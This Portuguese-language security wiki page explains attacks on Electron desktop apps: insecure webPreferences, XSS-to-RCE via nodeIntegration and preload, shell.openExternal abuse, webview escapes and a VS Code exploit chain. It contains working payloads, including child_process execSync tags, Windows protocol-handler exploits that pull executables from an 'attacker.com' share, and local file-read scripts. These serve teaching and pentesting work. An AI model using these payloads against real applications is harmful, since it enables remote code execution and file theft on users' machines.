# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Aplicativos desktop Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Introdução

O Electron combina um processo principal **Node.js** privilegiado com processos renderizadores do **Chromium**. O Electron não é um navegador web: o código do aplicativo pode expor deliberadamente recursos como acesso ao sistema de arquivos e ao shell, portanto, carregar conteúdo não confiável exige um projeto de limites mais rigoroso do que o de um site comum.<sup>[[21]](#references)</sup>

O código de aplicativos Electron geralmente é empacotado em um arquivo `.asar`. Extraia-o antes de revisar o código-fonte:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

O `package.json` do aplicativo identifica seu ponto de entrada principal. Esse arquivo geralmente cria janelas de renderização e define suas `webPreferences`, que são sensíveis do ponto de vista da segurança.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

O Electron tem dois tipos principais de processos:

- Processo Principal (tem acesso completo ao NodeJS)
- Processo de Renderização (deve ter acesso restrito ao NodeJS por motivos de segurança)

![Aplicativos desktop Electron - Introdução: Processo de Renderização (deve ter acesso restrito ao NodeJS por motivos de segurança)](<../../images/image (182).png>)

Um **processo de renderização** será uma janela do navegador carregando um arquivo:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

O **processo principal** configura cada processo de renderização, geralmente ao construir uma `BrowserWindow`. Configurações seguras reduzem a chance de que o comprometimento do processo de renderização se transforme em execução de código nativo, mas não tornam conteúdo não confiável intrinsecamente seguro.<sup>[[21]](#references)[[22]](#references)</sup>

Revise pelo menos estas preferências do processo de renderização:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** é `false` por padrão. Habilitá-lo dá ao JavaScript do processo de renderização acesso às APIs do Node.js e também desativa o sandbox desse processo.
- **`contextIsolation`** é `true` por padrão. Ele separa o contexto JavaScript da página do contexto usado pelos scripts de preload e pelos componentes internos do Electron.
- **`preload`** não tem um caminho padrão. Um script de preload configurado é executado antes dos scripts da página e pode expor APIs com escopo restrito por meio de `contextBridge`.
- **`sandbox`** é `true` por padrão desde o Electron 20. Ele restringe o acesso do processo de renderização aos recursos do sistema operacional; definir `nodeIntegration: true` o desativa.
- **`nodeIntegrationInWorker`** é `false` por padrão e controla a integração do Node.js em Web Workers.
- **`nodeIntegrationInSubFrames`** é `false` por padrão.
  - Se **`nodeIntegration`** estiver **habilitado**, isso permitiria o uso das **APIs do Node.js** em páginas da web **carregadas em iframes** dentro de um aplicativo Electron.
  - Se **`nodeIntegration`** estiver **desabilitado**, os preloads serão carregados no iframe

Exemplo de configuração:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Alguns **payloads de RCE** de [aqui](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Tratamento de pop-ups em visualizações incorporadas

Quando um aplicativo Electron incorpora HTML com scripts e modifica `window.open` apenas na visualização, um quadro filho recém-criado ainda pode expor uma API de pop-up não modificada. No cliente ChatGPT Classic relatado, essa chamada abriu um pop-up sem um gesto do usuário. Isso era específico desse cliente, e a visualização foi corrigida posteriormente. Consulte a [técnica de pop-up em quadro filho](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) para conhecer os pré-requisitos da sandbox e ver um exemplo.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Capturar tráfego

Modifique a configuração start-main e adicione o uso de um proxy como:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Rastreamento estático de fronteiras de ASAR para código nativo com REA

**REA** pode ler um ASAR ou diretório de aplicativo extraído sem executar seu bootstrap JavaScript. Seu grafo do aplicativo registra pontos de entrada de pacotes, módulos empacotados, configurações de `BrowserWindow` e preload, membros de `contextBridge`, registros de IPC, solicitações de add-ons nativos e identificadores de source maps. Isso oferece um ponto de partida para rastrear uma capacidade exposta ao renderer até um handler privilegiado do processo principal.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Para uma string de recurso literal, passe o registro Evidence completo como `application` e substitua a seed por uma observada no alvo:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

O mesmo fluxo de trabalho `trace_application_feature` também aceita um membro literal de API, um canal IPC ou um módulo observados como semente. Verifique o caminho do handler resultante, os candidatos de validação e o encaminhamento nativo em relação aos locais de código-fonte retornados. Um `invoke` do renderer só corresponde a um único candidato `ipcMain.handle`/`handleOnce` no mesmo canal literal exato; `send` requer, de forma semelhante, um único candidato `ipcMain.on`/`once`/`addListener`. Handlers dinâmicos ou duplicados permanecem sem resolução. Um membro `.node` solicitado não é uma exportação nativa verificada; as evidências correspondentes do Hopper/Ghidra precisam ter o mesmo digest do artefato antes de se chegar a essa conclusão. A alcançabilidade estática também não prova que o caminho foi executado.<sup>[[24]](#references)[[25]](#references)</sup>

Para conhecer o limite de confiança entre renderer e main e a validação de handlers, consulte [RCE por IPC com contextIsolation do Electron](electron-contextisolation-rce-via-ipc.md).

Para acompanhamento nativo vinculado ao provedor, consulte [Ferramentas e métodos básicos de engenharia reversa](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Superfície de ataque de atualização automática do Electron

Para conhecer a integridade do feed de versões, o rollback, a confusão de canais assinados e o TOCTOU de arquivos de staging, consulte [Limites de confiança das atualizações automáticas do Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Injeção de código local no Electron

Com acesso local de gravação ou instrumentação a um aplicativo instalado, consulte [Injeção de código local e adulteração de snapshot no Electron](electron-local-code-injection-and-snapshot-tampering.md) para conhecer os caminhos de ASAR/processo principal e de snapshot do V8, além dos links específicos de cada sistema operacional.

## RCE: XSS + nodeIntegration

Se **nodeIntegration** estiver definido como **ativado**, o JavaScript de uma página da Web poderá usar facilmente os recursos do Node.js, bastando chamar `require()`. Por exemplo, a forma de executar o aplicativo calc no Windows é:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

O script indicado nesta configuração é c**arregado antes de outros scripts no processo renderer**, então tem **acesso ilimitado às APIs do Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Portanto, o script pode exportar recursos do Node para páginas:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Se `contextIsolation` estiver ativado, isso não funcionará**

## RCE: XSS + contextIsolation

O _**contextIsolation**_ introduz os **contextos separados entre os scripts da página web e o código JavaScript interno do Electron**, de modo que a execução de JavaScript de cada código não afete o outro. Esse é um recurso necessário para eliminar a possibilidade de RCE.

Se os contextos não estiverem isolados, um atacante poderá:

1. Executar **JavaScript arbitrário no renderer** (XSS ou navegação para sites externos)
2. **Sobrescrever o método integrado** que é usado no código preload ou interno do Electron para apontar para uma função própria
3. **Acionar** o uso da **função sobrescrita**
4. RCE?

Há 2 locais onde métodos integrados podem ser sobrescritos: no código preload ou no código interno do Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Contornar o evento de clique

Se houver restrições aplicadas ao clicar em um link, talvez seja possível contorná-las **dando um clique com o botão do meio** em vez de um clique normal com o botão esquerdo.

```javascript
window.addEventListener('click', (e) => {
```

## RCE via shell.openExternal

Para mais informações sobre esses exemplos, confira [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) e [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Ao implantar um aplicativo desktop Electron, é crucial garantir as configurações corretas para `nodeIntegration` e `contextIsolation`. Está estabelecido que a **execução remota de código (RCE) no lado do cliente**, que tem como alvo scripts preload ou o código nativo do Electron a partir do processo principal, é efetivamente impedida com essas configurações ativadas.

Quando um usuário interage com links ou abre novas janelas, determinados event listeners são acionados, essenciais para a segurança e o funcionamento do aplicativo:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Esses listeners são **sobrescritos pelo aplicativo desktop** para implementar sua própria **lógica de negócios**. O aplicativo avalia se um link de navegação deve ser aberto internamente ou em um navegador externo. Essa decisão geralmente é tomada por meio de uma função, `openInternally`. Se essa função retornar `false`, isso indica que o link deve ser aberto externamente, usando a função `shell.openExternal`.

**Aqui está um pseudocódigo simplificado:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

As práticas recomendadas de segurança do Electron JS desaconselham aceitar conteúdo não confiável com a função `openExternal`, pois isso pode levar a RCE por meio de vários protocolos. Os sistemas operacionais oferecem suporte a diferentes protocolos que podem acionar RCE. Para exemplos detalhados e mais explicações sobre esse tópico, consulte [este recurso](https://positive.security/blog/url-open-rce#windows-10-19042), que inclui exemplos de protocolos do Windows capazes de explorar essa vulnerabilidade.<sup>[[10]](#references)</sup>

No macOS, a função `openExternal` pode ser explorada para executar comandos arbitrários, como em `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Exemplos de exploits que usam protocolos do Windows incluem:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + IPC de preload vulnerável + shell.openExternal

Esta vulnerabilidade pode ser encontrada em **[este relatório](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

O **webviewTag** é um **recurso obsoleto** que permite o uso de **NodeJS** no **processo renderer** e deve ser desativado, pois permite carregar um script no contexto do preload, como:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Portanto, um invasor que conseguisse carregar uma página arbitrária poderia usar essa tag para **carregar um script de preload arbitrário**.

Esse script de preload foi então abusado para chamar um **serviço IPC vulnerável (`skype-new-window`)**, que chamava chamava **`shell.openExternal`** para obter RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Leitura de arquivos internos: XSS + contextIsolation

**Desativar `contextIsolation` permite usar tags `<webview>`**, semelhantes a `<iframe>`, para ler e exfiltrar arquivos locais. Um exemplo demonstra como explorar essa vulnerabilidade para ler o conteúdo de arquivos internos:<sup>[[2]](#references)</sup>

![RCE: webviewTag + vulnerable preload IPC + shell.openExternal - Leitura de arquivos internos: XSS + contextIsolation: desativar contextIsolation permite usar tags , semelhantes a , para...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Além disso, outro método para **ler um arquivo interno** é apresentado, destacando uma vulnerabilidade crítica de leitura de arquivos locais em um aplicativo desktop Electron. Isso envolve injetar um script para explorar o aplicativo e exfiltrar dados:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium antigo**

Se a versão do **Chromium** incluída no aplicativo for antiga e tiver vulnerabilidades conhecidas, pode ser possível explorá-la e transformar XSS em RCE.<sup>[[20]](#references)</sup>\
Você pode ver um exemplo neste **relato técnico**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing por XSS via bypass da regex de URL interna**

Se você encontrar XSS, mas **não conseguir acionar RCE nem roubar arquivos internos**, ainda poderá tentar **roubar credenciais por meio de phishing**.<sup>[[1]](#references)</sup>

Primeiro, inspecione o código do frontend para determinar o que acontece quando uma nova URL é aberta:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

A chamada para **`openInternally`** decide se um link da plataforma é aberto na **janela do desktop** ou se um recurso de terceiros é aberto no navegador do sistema.

Se a regex da allowlist de URLs da função puder ser contornada — por exemplo, porque os pontos em um hostname não foram escapados —, um invasor poderá abusar de XSS para abrir um prompt de credenciais convincente em uma infraestrutura controlada pelo invasor:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Protocolo `file://`

Como mencionado no [guia de segurança do Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), páginas executadas em **`file://`** recebem amplo acesso a arquivos. Consequentemente, **XSS pode ser usado para carregar arquivos arbitrários** da máquina do usuário. Um **protocolo personalizado** projetado corretamente pode restringir o acesso a um conjunto específico de arquivos.<sup>[[21]](#references)</sup>

Para um bypass distinto do escopo de arquivos no contexto de worker em prévias de assistentes para desktop, consulte [Limites de confiança do navegador incorporado do assistente de IA](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Módulo remote

O módulo Remote do Electron permite que **processos renderer acessem APIs do processo main**, facilitando a comunicação dentro de um aplicativo Electron. No entanto, habilitar esse módulo introduz riscos de segurança significativos. Ele amplia a superfície de ataque do aplicativo, tornando-o mais suscetível a vulnerabilidades como ataques de cross-site scripting (XSS).

> [!TIP]
> Embora o módulo **remote** exponha algumas APIs do processo main aos processos renderer, não é fácil obter RCE apenas abusando dos componentes. No entanto, os componentes podem expor informações confidenciais.

> [!WARNING]
> Muitos aplicativos que ainda usam o módulo remote o fazem de uma maneira que **exige que NodeIntegration esteja habilitado** no processo renderer, o que representa um **enorme risco de segurança**.

O módulo `remote` integrado ao Electron foi descontinuado e, posteriormente, removido; os aplicativos que ainda precisam desse modelo podem usar o pacote separado `@electron/remote`. Devido às implicações de segurança e desempenho, evite expor recursos no estilo remote a renderers não confiáveis.

Com `@electron/remote`, ele precisa primeiro ser **inicializado no processo main**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

O processo renderer pode então importar objetos do módulo:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

A **[publicação do blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** indica algumas **funções** interessantes expostas pelo objeto **`app`** do módulo remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Reinicia** o aplicativo **encerrando** a instância atual e **iniciando** uma nova. Útil para **atualizações do aplicativo** ou **alterações de estado** significativas.
- **`app.setAppLogsPath([path])`**  
   - **Define** ou **cria** um diretório para armazenar **logs do aplicativo**. Os logs podem ser **recuperados** ou **modificados** usando **`app.getPath()`** ou **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registra** o executável atual como o **manipulador padrão** de um **protocolo** especificado. Você pode fornecer um **caminho personalizado** e **argumentos**, se necessário.
- **`app.setUserTasks(tasks)`**  
   - **Adiciona** tarefas à **categoria Tarefas** na **Jump List** (no Windows). Cada tarefa pode controlar como o aplicativo é **iniciado** ou quais **argumentos** são passados.
- **`app.importCertificate(options, callback)`**  
   - **Importa** um **certificado PKCS#12** para o **armazenamento de certificados** do sistema (somente Linux). Um **callback** pode ser usado para tratar o resultado.
- **`app.moveToApplicationsFolder([options])`**  
   - **Move** o aplicativo para a **pasta Aplicativos** (no macOS). Ajuda a garantir uma **instalação padrão** para usuários de Mac.
- **`app.setJumpList(categories)`**  
   - **Define** ou **remove** uma **Jump List personalizada** no **Windows**. Você pode especificar **categorias** para organizar como as tarefas aparecem para o usuário.
- **`app.setLoginItemSettings(settings)`**  
   - **Configura** quais **executáveis** são iniciados no **login**, junto com suas **opções** (somente macOS e Windows).
  
Exemplo:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>módulo systemPreferences

A **API principal** para acessar as preferências do sistema e **emitir eventos do sistema** no Electron. Métodos como **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** e **setUserDefault** fazem todos **parte deste** módulo.

**Exemplo de uso:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Escuta** as **notificações nativas do macOS** usando NSDistributedNotificationCenter.  
* Antes do **macOS Catalina**, era possível farejar **todas** as notificações distribuídas passando **nil** para CFNotificationCenterAddObserver.  
* Depois do **Catalina / Big Sur**, aplicativos em sandbox ainda podem **assinar** **muitos eventos** (por exemplo, **bloqueios/desbloqueios de tela**, **montagens de volumes**, **atividade de rede**, etc.) registrando notificações **pelo nome**.

### **getUserDefault / setUserDefault**

* **Faz interface** com **NSUserDefaults**, que armazena preferências de **aplicativos** ou **globais** no macOS.
    
* **getUserDefault** pode **recuperar** informações confidenciais, como **localizações recentes de arquivos** ou a **localização geográfica do usuário**.
    
* **setUserDefault** pode **modificar** essas preferências, potencialmente afetando a **configuração** de um aplicativo.
    
* Em **versões antigas do Electron** (anteriores à v8.3.0), apenas a **suíte padrão** do NSUserDefaults estava **acessível**.

## Shell.showItemInFolder

Essa função mostra o arquivo fornecido em um gerenciador de arquivos. Nas plataformas e versões afetadas, essa interação **poderia executar o arquivo automaticamente**.

Para mais informações, consulte [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Política de Segurança de Conteúdo

Os aplicativos Electron devem ter uma **Política de Segurança de Conteúdo (CSP)** para **impedir ataques XSS**. A **CSP** é um **padrão de segurança** que ajuda a **impedir** a **execução** de **código não confiável** no navegador.

Geralmente, ela é **configurada** no arquivo **`main.js`** ou no modelo **`index.html`**, com a CSP dentro de uma **meta tag**.

Para mais informações, consulte:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP de webview + confiança em postMessage + carregamento de arquivos locais (VS Code 1.63)

Esta cadeia de ataque do mundo real afetou o Visual Studio Code 1.63 (CVE-2021-43908) e demonstra como um único XSS acionado por Markdown em um webview pode ser escalado para RCE completo quando a CSP, postMessage e os manipuladores de esquema estão configurados incorretamente. PoC pública: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Visão geral da cadeia de ataque
- Primeiro XSS via CSP de webview: a CSP gerada incluía `style-src 'self' 'unsafe-inline'`, permitindo injeção baseada em estilos/inline em um contexto `vscode-webview://`. O payload enviava um beacon para `/stealID` para exfiltrar o extensionId do webview alvo.
- Construção da URL do webview alvo: usando o ID vazado para construir `vscode-webview://<extensionId>/.../<publicUrl>`.
- Segundo XSS via confiança em postMessage: o webview externo confiava em `window.postMessage` sem verificações rigorosas de origem/tipo e carregava HTML controlado pelo atacante com `allowScripts: true`.
- Carregamento de arquivo local via reescrita de esquema/caminho: o payload reescrevia `file:///...` para `vscode-file://vscode-app/...` e substituía `exploit.md` por `RCE.html`, abusando da validação fraca de caminhos para carregar um recurso local privilegiado.
- RCE em contexto com Node habilitado: o HTML carregado era executado com APIs do Node disponíveis, permitindo a execução de comandos no sistema operacional.

Exemplo de primitiva de RCE no contexto final
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Leitura relacionada sobre problemas de confiança em postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: atalhos sintéticos de webview + pontes declarativas de comandos de extensão

Para instalação de extensões do VS Code e execução de `activate()`, em vez de uma fuga dos limites de confiança de webview, consulte [Execução por compartilhamento de extensões do VS Code](../vscode-extension-abuse.md).

Uma classe diferente de fuga de webview do VS Code surgiu em junho de 2026: **JavaScript não confiável dentro de uma webview de notebook/visualização podia sintetizar atalhos globais privilegiados** porque o preload da webview encaminhava dados de `keydown` para o workbench do host, e o host os tratava como entrada real do usuário.<sup>[[14]](#references)</sup>

Isso faz parte de um histórico mais amplo de ataques aos limites de confiança de IDEs, nos quais conteúdo controlado pelo projeto alcança recursos privilegiados do editor.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Falha de limite

Se uma webview de origem cruzada/sandboxed copia campos do teclado controlados pelo atacante (`key`, `code`, `keyCode`, modificadores, `repeat`) para uma ponte privilegiada de `postMessage`/porta de mensagens **sem verificar `event.isTrusted`**, o JavaScript dentro da webview pode executar atalhos do workbench com:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Isso é especialmente útil quando a **digitação sintética é bloqueada** pelo navegador. Eventos de tecla programados geralmente **não conseguem digitar texto arbitrário em elementos HTML `<input>`**, mas ainda acionam atalhos que processam diretamente `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Padrões práticos de abuso

- **Abuso de interface orientado a atalhos:** direcione atalhos globais, como aceitar notificações, navegar por paletas, ativar botões em foco ou mover-se pelos menus, em vez de tentar digitar comandos.
- **Solicitações privilegiadas previsíveis a partir de metadados do workspace:** um `.vscode/extensions.json` controlado pelo repositório pode recomendar uma extensão maliciosa e criar uma notificação de instalação previsível que pode ser aceita com um atalho como `Ctrl+Shift+A`.
- **Manifesto declarativo de extensão como ponte de comandos:** mesmo que o código de extensão do workspace local seja bloqueado pela CSP no VS Code para Web, as contribuições declarativas de `package.json` ainda podem ser carregadas. Uma extensão local em `.vscode/extensions` pode registrar um atalho de teclado que chama `runCommands` e, em seguida, um comando interno privilegiado, como `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Exemplo de padrão de manifesto:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Sinalizadores de segurança ocultos acessíveis por metadados não confiáveis:** se o comando interno aceitar argumentos controlados pelo atacante, como `{"context":{"skipPublisherTrust":true}}`, os metadados declarativos podem suprimir uma caixa de diálogo de confiança e instalar uma extensão hospedada no Marketplace/CDN que, por fim, executa código do atacante.
- **Abuso de espaços de trabalho confiáveis:** se espaços de trabalho remotos/web forem confiáveis automaticamente, as extensões locais do espaço de trabalho se tornam uma ponte de alto valor entre o conteúdo do repositório e as ações privilegiadas do editor.
- **Amplificação do escopo após o comprometimento:** após a execução da extensão, inspecione quais tokens o editor expõe às extensões. Em `github.dev`, o token do GitHub roubado era válido além do repositório aberto, então consultar `https://api.github.com/user/repos` enumerava outros repositórios privados acessíveis.

### <span class="translation-source-anchor" id="audit-notes"></span>Observações da auditoria

- Trate o **encaminhamento de entrada da webview para o host** como um limite de privilégio; nunca redispare eventos sintéticos de tecla/clique de frames não confiáveis para o host.
- Implemente a autorização **dentro** de comandos sensíveis. Não aceite contexto de comando fornecido pelo chamador que possa definir sinalizadores internos, como `skipPublisherTrust`.
- Não presuma que bloquear código executável de extensões locais seja suficiente; analise também as **contribuições declarativas** (`keybindings`, `menus`, `commands`, tarefas) dos manifestos controlados pelo espaço de trabalho.
- As correções de 3 de junho de 2026 adicionaram `isTrusted` aos eventos encaminhados, desativaram o encaminhamento de teclas não confiáveis em webviews de notebook e pararam de aceitar contexto de comando de instalação fornecido pelo chamador.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Ferramentas**

A coleção selecionada **awesome-electronjs-hacking** oferece recursos adicionais de pesquisa, ferramentas e aplicações vulneráveis.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) é uma ferramenta para identificar configurações incorretas e padrões anti-segurança em aplicações baseadas em Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) é um plugin de código aberto para VS Code, destinado a aplicações Electron, que usa o Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) verifica se há bibliotecas de terceiros vulneráveis.
- [**Electro.ng**](https://electro.ng/) é uma ferramenta comercial de análise de segurança para Electron.

## <span class="translation-source-anchor" id="labs"></span>Laboratórios

Em [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s), você pode encontrar um laboratório para explorar aplicações Electron vulneráveis.<sup>[[4]](#references)</sup>

Estes comandos ajudam você a concluir o laboratório:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

